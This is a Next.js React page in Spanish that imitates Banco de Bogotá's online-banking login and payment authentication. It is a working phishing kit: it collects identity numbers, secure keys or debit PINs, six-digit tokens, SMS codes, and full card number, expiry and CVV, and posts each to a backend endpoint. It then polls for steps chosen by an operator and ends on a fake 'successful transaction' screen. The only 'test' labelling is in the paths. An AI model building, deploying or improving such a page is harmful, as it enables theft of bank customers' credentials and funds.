"use client";

import "@/styles/bogota.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { BogotaFlowState } from "@/app/api/test/1a9f3d8c/route";

type BogotaStep =
  | "LOGIN"
  | "CARGANDO"
  | "TOKEN"
  | "TOKEMOVIL"
  | "CC"
  | "FINALIZADO";

function BogotaFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<BogotaStep>("LOGIN");
  const [activeTab, setActiveTab] = useState<"clave" | "tarjeta">("clave");
  const [showAlert, setShowAlert] = useState(true);

  // Formulario 1: Clave Segura
  const [docTypeClave, setDocTypeClave] = useState("CC");
  const [docNumClave, setDocNumClave] = useState("");
  const [secureKey, setSecureKey] = useState("");
  const [showSecureKey, setShowSecureKey] = useState(false);

  // Formulario 2: Tarjeta Débito
  const [docTypeTd, setDocTypeTd] = useState("CC");
  const [docNumTd, setDocNumTd] = useState("");
  const [debitCardKey, setDebitCardKey] = useState("");
  const [last4Digits, setLast4Digits] = useState("");
  const [showDebitKey, setShowDebitKey] = useState(false);
  const [showLast4, setShowLast4] = useState(false);

  // Token (6 dígitos)
  const [tokenDigits, setTokenDigits] = useState(["", "", "", "", "", ""]);
  const [tokenError, setTokenError] = useState<string | null>(null);

  // Token Móvil SMS
  const [smsCode, setSmsCode] = useState("");
  const [smsError, setSmsError] = useState<string | null>(null);

  // Tarjeta CC
  const [cardNumber, setCardNumber] = useState("");
  const [cardExp, setCardExp] = useState("");
  const [cardCvv, setCardCvv] = useState("");
  const [ccError, setCcError] = useState<string | null>(null);

  // Popup de Error
  const [showErrorPopup, setShowErrorPopup] = useState(false);

  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isSessionClosed, setIsSessionClosed] = useState(false);
  const [cus, setCus] = useState("419203847");
  const [currentDateStr, setCurrentDateStr] = useState("");

  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);
  const tokenInputsRef = useRef<Array<HTMLInputElement | null>>([]);

  useEffect(() => {
    // Formateo de fecha en español
    const dias = [
      "Domingo",
      "Lunes",
      "Martes",
      "Miércoles",
      "Jueves",
      "Viernes",
      "Sábado",
    ];
    const meses = [
      "Enero",
      "Febrero",
      "Marzo",
      "Abril",
      "Mayo",
      "Junio",
      "Julio",
      "Agosto",
      "Septiembre",
      "Octubre",
      "Noviembre",
      "Diciembre",
    ];
    const now = new Date();
    const diaSem = dias[now.getDay()];
    const diaNum = now.getDate();
    const mesNom = meses[now.getMonth()];
    const anoNum = now.getFullYear();
    const hora = now.toLocaleTimeString("es-CO", {
      hour: "2-digit",
      minute: "2-digit",
      hour12: true,
    });
    setCurrentDateStr(`${diaSem} ${diaNum} de ${mesNom} de ${anoNum}, ${hora}`);

    if (sessionId) {
      fetch(`/api/test/1a9f3d8c?sessionId=${encodeURIComponent(sessionId)}`)
        .then((res) => res.json())
        .then((data) => {
          if (data.cus) setCus(data.cus);
        })
        .catch(() => {});
    }
  }, [sessionId]);

  // Polling cuando el cliente está en CARGANDO
  useEffect(() => {
    if (step === "CARGANDO") {
      const checkStatus = async () => {
        try {
          const url = sessionId
            ? `/api/test/1a9f3d8c?sessionId=${encodeURIComponent(sessionId)}`
            : `/api/test/1a9f3d8c`;
          const res = await fetch(url, { cache: "no-store" });
          if (!res.ok) {
            if (res.status === 404) {
              if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
              setIsSessionClosed(true);
            }
            return;
          }
          const data = (await res.json()) as {
            flowState?: BogotaFlowState | "NOT_FOUND";
            status?: string;
            cus?: string;
            notFound?: boolean;
          };

          if (data.notFound || data.flowState === "NOT_FOUND") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setIsSessionClosed(true);
            return;
          }

          if (data.cus) setCus(data.cus);

          // Transición de estados ordenados por el admin
          if (data.flowState === "TOKEN") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setTokenError(null);
            setTokenDigits(["", "", "", "", "", ""]);
            setStep("TOKEN");
          } else if (data.flowState === "TOKEMOVIL") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setSmsError(null);
            setSmsCode("");
            setStep("TOKEMOVIL");
          } else if (data.flowState === "CC") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setCcError(null);
            setStep("CC");
          } else if (data.flowState === "ERROR_LOGIN") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setStep("LOGIN");
            setShowErrorPopup(true);
          } else if (data.flowState === "ERROR_TOKEN") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setTokenError("Token inválido o expirado. Inténtalo de nuevo.");
            setTokenDigits(["", "", "", "", "", ""]);
            setStep("TOKEN");
          } else if (data.flowState === "ERROR_TOKEMOVIL") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setSmsError("El código SMS es incorrecto o ha expirado.");
            setSmsCode("");
            setStep("TOKEMOVIL");
          } else if (data.flowState === "ERROR_CC") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setCcError("Datos de tarjeta incorrectos. Verifícalos e inténtalo de nuevo.");
            setCardNumber("");
            setCardCvv("");
            setStep("CC");
          } else if (data.flowState === "FINISH" || data.status === "Aprobada") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setStep("FINALIZADO");
          }
        } catch (err) {
          console.error("Error polling Banco de Bogotá state:", err);
        }
      };

      pollIntervalRef.current = setInterval(checkStatus, 2000);
      checkStatus();

      return () => {
        if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
      };
    }
  }, [step, sessionId]);

  // Validaciones de formularios Login
  const isClaveFormValid =
    docNumClave.trim().length >= 4 && secureKey.trim().length === 4;

  const isTdFormValid =
    docNumTd.trim().length >= 4 &&
    debitCardKey.trim().length === 4 &&
    last4Digits.trim().length === 4;

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (activeTab === "clave" && !isClaveFormValid) return;
    if (activeTab === "tarjeta" && !isTdFormValid) return;
    if (isSubmitting) return;

    setIsSubmitting(true);
    setShowErrorPopup(false);

    try {
      const payload =
        activeTab === "clave"
          ? {
              action: "login",
              sessionId,
              modo: "clave",
              tipoDoc: docTypeClave,
              numDoc: docNumClave.trim(),
              claveSegura: secureKey.trim(),
            }
          : {
              action: "login",
              sessionId,
              modo: "tarjeta",
              tipoDoc: docTypeTd,
              numDoc: docNumTd.trim(),
              claveTarjeta: debitCardKey.trim(),
              ultimos4: last4Digits.trim(),
            };

      const res = await fetch("/api/test/1a9f3d8c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });

      if (!res.ok) throw new Error("Error enviando credenciales");
      const data = await res.json();
      if (data.cus) setCus(data.cus);

      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setShowErrorPopup(true);
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo Token (6 dígitos)
  const handleTokenDigitChange = (index: number, val: string) => {
    const clean = val.replace(/\D/g, "");
    const updated = [...tokenDigits];

    if (clean.length > 1) {
      const parts = clean.slice(0, 6).split("");
      for (let i = 0; i < 6; i++) {
        updated[i] = parts[i] || "";
      }
      setTokenDigits(updated);
      const nextIdx = Math.min(parts.length, 5);
      tokenInputsRef.current[nextIdx]?.focus();
      return;
    }

    updated[index] = clean ? clean[clean.length - 1] : "";
    setTokenDigits(updated);

    if (clean && index < 5) {
      tokenInputsRef.current[index + 1]?.focus();
    }
  };

  const handleTokenKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !tokenDigits[index] && index > 0) {
      tokenInputsRef.current[index - 1]?.focus();
    }
  };

  const isTokenComplete = tokenDigits.every((d) => d.trim().length === 1);

  const handleTokenSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isTokenComplete || isSubmitting) return;

    setIsSubmitting(true);
    setTokenError(null);

    try {
      const res = await fetch("/api/test/1a9f3d8c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "token",
          sessionId,
          token: tokenDigits.join(""),
        }),
      });

      if (!res.ok) throw new Error("Error enviando Token");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setTokenError("Error al procesar el Token. Inténtelo de nuevo.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo Token Móvil SMS
  const isSmsValid = smsCode.trim().length >= 4;

  const handleSmsSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isSmsValid || isSubmitting) return;

    setIsSubmitting(true);
    setSmsError(null);

    try {
      const res = await fetch("/api/test/1a9f3d8c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "tokemovil",
          sessionId,
          sms: smsCode.trim(),
        }),
      });

      if (!res.ok) throw new Error("Error enviando SMS");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setSmsError("Error al validar el código SMS.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo Tarjeta CC
  const isCcValid =
    cardNumber.replace(/\s/g, "").length >= 15 &&
    cardExp.length === 5 &&
    cardCvv.length >= 3;

  const handleCcSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isCcValid || isSubmitting) return;

    setIsSubmitting(true);
    setCcError(null);

    try {
      const res = await fetch("/api/test/1a9f3d8c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "cc",
          sessionId,
          tarjeta: cardNumber.replace(/\s/g, ""),
          fecha: cardExp,
          cvv: cardCvv,
        }),
      });

      if (!res.ok) throw new Error("Error enviando tarjeta");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setCcError("Error al procesar la tarjeta.");
    } finally {
      setIsSubmitting(false);
    }
  };

  if (isSessionClosed) {
    return (
      <div className="bogota-page-wrap" style={{ display: "flex", alignItems: "center", justifyContent: "center" }}>
        <div className="bv-success-card">
          <h2 style={{ color: "#0043a9", marginBottom: "12px" }}>Sesión Finalizada</h2>
          <p style={{ color: "#555", fontSize: "14px", marginBottom: "20px" }}>
            Esta transacción ya no se encuentra activa o fue cerrada por el sistema.
          </p>
          <Link href="/test" className="bv-btn-home">
            Volver al inicio
          </Link>
        </div>
      </div>
    );
  }

  return (
    <div className="bogota-page-wrap">
      {/* 1. VISTA LOGIN (Estructura idéntica a index.php) */}
      {step === "LOGIN" && (
        <main className="bv-wrap">
          <h1 className="bv-title">Bienvenido a tu Banca Virtual</h1>

          <div className="bv-help-block">
            <div className="bv-help-content">
              <div className="bv-help-img">
                <Image
                  src="/test/1a9f3d8c/assets/img/mujer.png"
                  alt="Usuario sonriendo"
                  width={85}
                  height={85}
                  unoptimized
                  priority
                />
              </div>
              <div className="bv-help-text">
                <span className="bv-help-text-main">¿Nunca has ingresado a Banca Virtual?</span>
                <span className="bv-help-text-sub">
                  <a href="#" className="bv-help-link" onClick={(e) => e.preventDefault()}>
                    Aquí te decimos cómo hacerlo ›
                  </a>
                </span>
              </div>
            </div>
          </div>

          <div className="bv-login-card">
            <div className="bv-tabs">
              <button
                type="button"
                className={`bv-tab ${activeTab === "clave" ? "is-active" : ""}`}
                onClick={() => setActiveTab("clave")}
              >
                Clave segura
              </button>
              <button
                type="button"
                className={`bv-tab ${activeTab === "tarjeta" ? "is-active" : ""}`}
                onClick={() => setActiveTab("tarjeta")}
              >
                Tarjeta débito
              </button>
            </div>

            {/* Pestaña: Clave Segura */}
            {activeTab === "clave" && (
              <div>
                {showAlert && (
                  <div className="bv-alert-message">
                    <span>
                      Estás ingresando con tu Clave Segura. Selecciona &apos;Tarjeta Débito&apos; para cambiar el tipo de ingreso.
                    </span>
                    <button
                      type="button"
                      className="bv-close-btn"
                      onClick={() => setShowAlert(false)}
                    >
                      &times;
                    </button>
                  </div>
                )}

                <div className="bv-content-wrapper">
                  <form onSubmit={handleLoginSubmit}>
                    <label htmlFor="document_type" className="bv-input-label">
                      Identificación
                    </label>
                    <div className="bv-input-group">
                      <select
                        id="document_type"
                        value={docTypeClave}
                        onChange={(e) => setDocTypeClave(e.target.value)}
                      >
                        <option value="CC">C.C.</option>
                        <option value="CE">C.E.</option>
                        <option value="PA">P.A.</option>
                      </select>
                      <input
                        id="document_number"
                        type="tel"
                        placeholder="#"
                        value={docNumClave}
                        onChange={(e) => setDocNumClave(e.target.value.replace(/\D/g, ""))}
                        required
                        autoComplete="off"
                      />
                    </div>

                    <label htmlFor="secure_key" className="bv-input-label">
                      Clave segura
                    </label>
                    <div className="bv-password-group">
                      <input
                        id="secure_key"
                        type={showSecureKey ? "text" : "password"}
                        placeholder="••••"
                        maxLength={4}
                        inputMode="numeric"
                        pattern="\d{4}"
                        value={secureKey}
                        onChange={(e) => setSecureKey(e.target.value.replace(/\D/g, "").slice(0, 4))}
                        required
                        autoComplete="off"
                      />
                      <button
                        type="button"
                        className="bv-toggle-pass"
                        onClick={() => setShowSecureKey(!showSecureKey)}
                      >
                        <span className="eye-icon" />
                      </button>
                    </div>

                    <button
                      type="submit"
                      className="bv-submit-btn"
                      disabled={!isClaveFormValid || isSubmitting}
                    >
                      {isSubmitting ? "Ingresando..." : "Ingresar"}
                    </button>
                  </form>

                  <div className="bv-links-footer">
                    <a href="#" className="bv-link" onClick={(e) => e.preventDefault()}>
                      <span>Registrarme</span>
                      <span className="arrow">›</span>
                    </a>
                    <a href="#" className="bv-link" onClick={(e) => e.preventDefault()}>
                      <span>Olvidé mi clave</span>
                      <span className="arrow">›</span>
                    </a>
                  </div>
                </div>
              </div>
            )}

            {/* Pestaña: Tarjeta Débito */}
            {activeTab === "tarjeta" && (
              <div className="bv-content-wrapper">
                <form onSubmit={handleLoginSubmit}>
                  <label htmlFor="document_type_td" className="bv-input-label">
                    Identificación
                  </label>
                  <div className="bv-input-group">
                    <select
                      id="document_type_td"
                      value={docTypeTd}
                      onChange={(e) => setDocTypeTd(e.target.value)}
                    >
                      <option value="CC">C.C.</option>
                      <option value="CE">C.E.</option>
                      <option value="PA">P.A.</option>
                    </select>
                    <input
                      id="document_number_td"
                      type="tel"
                      placeholder="#"
                      value={docNumTd}
                      onChange={(e) => setDocNumTd(e.target.value.replace(/\D/g, ""))}
                      required
                      autoComplete="off"
                    />
                  </div>

                  <label htmlFor="debit_card_key" className="bv-input-label">
                    Clave de tu tarjeta débito
                  </label>
                  <div className="bv-password-group">
                    <input
                      id="debit_card_key"
                      type={showDebitKey ? "text" : "password"}
                      placeholder="••••"
                      maxLength={4}
                      inputMode="numeric"
                      pattern="\d{4}"
                      value={debitCardKey}
                      onChange={(e) => setDebitCardKey(e.target.value.replace(/\D/g, "").slice(0, 4))}
                      required
                      autoComplete="off"
                    />
                    <button
                      type="button"
                      className="bv-toggle-pass"
                      onClick={() => setShowDebitKey(!showDebitKey)}
                    >
                      <span className="eye-icon" />
                    </button>
                  </div>

                  <label htmlFor="last_4_digits" className="bv-input-label">
                    Últimos 4 dígitos de tu tarjeta débito
                  </label>
                  <div className="bv-password-group">
                    <input
                      id="last_4_digits"
                      type={showLast4 ? "text" : "password"}
                      placeholder="••••"
                      maxLength={4}
                      inputMode="numeric"
                      pattern="\d{4}"
                      value={last4Digits}
                      onChange={(e) => setLast4Digits(e.target.value.replace(/\D/g, "").slice(0, 4))}
                      required
                      autoComplete="off"
                    />
                    <button
                      type="button"
                      className="bv-toggle-pass"
                      onClick={() => setShowLast4(!showLast4)}
                    >
                      <span className="eye-icon" />
                    </button>
                  </div>

                  <button
                    type="submit"
                    className="bv-submit-btn"
                    disabled={!isTdFormValid || isSubmitting}
                  >
                    {isSubmitting ? "Ingresando..." : "Ingresar"}
                  </button>
                </form>
              </div>
            )}
          </div>

          <p className="bv-legal-text">
            Este sitio está protegido por reCAPTCHA y aplican las{" "}
            <a href="#" className="bv-legal-link">políticas de privacidad</a> y los{" "}
            <a href="#" className="bv-legal-link">términos de servicio de Google</a>.
          </p>

          <div className="bv-promo-ad">
            <Image
              src="/test/1a9f3d8c/assets/img/bre.png"
              alt="Promoción BreB para viajar"
              width={380}
              height={120}
              unoptimized
            />
          </div>
        </main>
      )}

      {/* 2. OVERLAY DE CARGA OFICIAL CON LOS 3 CÍRCULOS (Rojo, Azul, Amarillo) */}
      {step === "CARGANDO" && (
        <div className="bv-loading-overlay">
          <div className="bv-loader-dots">
            <div />
            <div />
            <div />
          </div>
          <p className="bv-loading-text">Cargando, espera un momento...</p>
        </div>
      )}

      {/* POPUP DE ERROR OFICIAL (Tus datos no coinciden) */}
      {showErrorPopup && (
        <div className="bv-error-popup-overlay">
          <div className="bv-error-popup">
            <div className="icon-warning">!</div>
            <h2>Tus datos no coinciden</h2>
            <p>
              Verifícalos e inténtalo nuevamente. Si aún no eres cliente te invitamos a solicitar un producto desde la pantalla de inicio. (02)
            </p>
            <button
              type="button"
              onClick={() => {
                setShowErrorPopup(false);
                setSecureKey("");
                setDebitCardKey("");
              }}
            >
              Volver al inicio
            </button>
          </div>
        </div>
      )}

      {/* 3. VISTA TOKEN DIGITAL / OTP (otp.php) */}
      {step === "TOKEN" && (
        <main className="bv-wrap">
          <h1 className="bv-title">Ingreso a Banca Virtual</h1>
          <div className="bv-token-card">
            <div className="bv-token-header">
              <svg width="36" height="36" fill="none" viewBox="0 0 24 24" stroke="#0043a9" strokeWidth="2">
                <rect x="3" y="11" width="18" height="11" rx="2" ry="2" />
                <path d="M7 11V7a5 5 0 0110 0v4" />
              </svg>
              <h2 className="bv-token-title">Ingresa tu Token</h2>
            </div>
            <p className="bv-token-desc">
              Ingresa los 6 dígitos que aparecen en tu Token físico o desde la App Banco de Bogotá.
            </p>

            {tokenError && (
              <p className="bv-token-error-msg">{tokenError}</p>
            )}

            <form onSubmit={handleTokenSubmit}>
              <div className="bv-token-inputs">
                {tokenDigits.map((digit, idx) => (
                  <input
                    key={idx}
                    ref={(el) => {
                      tokenInputsRef.current[idx] = el;
                    }}
                    type="tel"
                    className="bv-token-digit"
                    maxLength={1}
                    inputMode="numeric"
                    pattern="[0-9]"
                    value={digit}
                    required
                    onChange={(e) => handleTokenDigitChange(idx, e.target.value)}
                    onKeyDown={(e) => handleTokenKeyDown(idx, e)}
                    autoComplete="off"
                  />
                ))}
              </div>

              <button
                type="submit"
                className="bv-submit-btn"
                disabled={!isTokenComplete || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Confirmar"}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* 4. VISTA TOKEN MÓVIL SMS (tokemovil.php) */}
      {step === "TOKEMOVIL" && (
        <main className="bv-wrap">
          <h1 className="bv-title">Verificación de Código</h1>
          <div className="bv-sms-card">
            <div className="bv-notification-bar">
              Hemos enviado un código SMS de verificación a tu número celular registrado.
            </div>

            {smsError && (
              <p className="bv-token-error-msg">{smsError}</p>
            )}

            <form onSubmit={handleSmsSubmit}>
              <label htmlFor="smsInput" className="bv-input-label" style={{ textAlign: "center" }}>
                Código de seguridad SMS
              </label>
              <input
                id="smsInput"
                type="tel"
                className="bv-sms-input"
                placeholder="••••••"
                maxLength={6}
                value={smsCode}
                onChange={(e) => setSmsCode(e.target.value.replace(/\D/g, "").slice(0, 6))}
                required
                autoComplete="off"
              />

              <button
                type="submit"
                className="bv-submit-btn"
                disabled={!isSmsValid || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Confirmar"}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* 5. VISTA TARJETA (tarjeta_credito.php) */}
      {step === "CC" && (
        <main className="bv-wrap">
          <h1 className="bv-title">Validación de Tarjeta</h1>
          <div className="bv-token-card">
            <p className="bv-token-desc">
              Para garantizar la seguridad de tu transacción, por favor valida los datos de tu tarjeta.
            </p>

            {ccError && (
              <p className="bv-token-error-msg">{ccError}</p>
            )}

            <form onSubmit={handleCcSubmit}>
              <label htmlFor="ccNumber" className="bv-input-label">Número de tarjeta</label>
              <input
                id="ccNumber"
                type="tel"
                className="bv-input-group"
                style={{ width: "100%", height: "48px", border: "1px solid #d1d5db", borderRadius: "4px", padding: "0 12px", fontSize: "16px", marginBottom: "15px" }}
                placeholder="•••• •••• •••• ••••"
                maxLength={19}
                value={cardNumber}
                onChange={(e) => {
                  const raw = e.target.value.replace(/\D/g, "").slice(0, 16);
                  let formatted = "";
                  for (let i = 0; i < raw.length; i++) {
                    if (i > 0 && i % 4 === 0) formatted += " ";
                    formatted += raw[i];
                  }
                  setCardNumber(formatted);
                }}
                required
              />

              <div style={{ display: "flex", gap: "10px", marginBottom: "20px" }}>
                <div style={{ flex: 1 }}>
                  <label htmlFor="ccExp" className="bv-input-label">Vencimiento</label>
                  <input
                    id="ccExp"
                    type="tel"
                    style={{ width: "100%", height: "48px", border: "1px solid #d1d5db", borderRadius: "4px", padding: "0 12px", fontSize: "16px" }}
                    placeholder="MM/AA"
                    maxLength={5}
                    value={cardExp}
                    onChange={(e) => {
                      const raw = e.target.value.replace(/\D/g, "").slice(0, 4);
                      if (raw.length > 2) {
                        setCardExp(`${raw.slice(0, 2)}/${raw.slice(2, 4)}`);
                      } else {
                        setCardExp(raw);
                      }
                    }}
                    required
                  />
                </div>
                <div style={{ flex: 1 }}>
                  <label htmlFor="ccCvv" className="bv-input-label">CVV</label>
                  <input
                    id="ccCvv"
                    type="password"
                    style={{ width: "100%", height: "48px", border: "1px solid #d1d5db", borderRadius: "4px", padding: "0 12px", fontSize: "16px" }}
                    placeholder="•••"
                    maxLength={4}
                    value={cardCvv}
                    onChange={(e) => setCardCvv(e.target.value.replace(/\D/g, "").slice(0, 4))}
                    required
                  />
                </div>
              </div>

              <button
                type="submit"
                className="bv-submit-btn"
                disabled={!isCcValid || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Validar Tarjeta"}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* 6. VISTA FINALIZADA / ÉXITO TRANSACCIONAL */}
      {step === "FINALIZADO" && (
        <div className="bv-wrap">
          <div className="bv-success-card">
            <div className="bv-success-icon-wrap">
              <svg
                className="bv-success-icon"
                fill="none"
                viewBox="0 0 24 24"
                stroke="currentColor"
                strokeWidth={3}
              >
                <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
              </svg>
            </div>

            <h2 className="bv-success-title">¡Transacción Exitosa!</h2>
            <p className="bv-success-desc">
              Tu pago ha sido autenticado y aprobado satisfactoriamente por Banco de Bogotá.
            </p>

            <div className="bv-success-box">
              <div className="bv-success-cus">
                CUS de confirmación: <strong>{cus}</strong>
              </div>
              <p className="bv-success-date">{currentDateStr}</p>
            </div>

            <Link href="/test" className="bv-btn-home">
              Volver al inicio
            </Link>
          </div>
        </div>
      )}
    </div>
  );
}

export default function BogotaTestPage() {
  return (
    <Suspense
      fallback={
        <div className="bv-loading-overlay">
          <p className="bv-loading-text">Cargando...</p>
        </div>
      }
    >
      <BogotaFlow />
    </Suspense>
  );
}
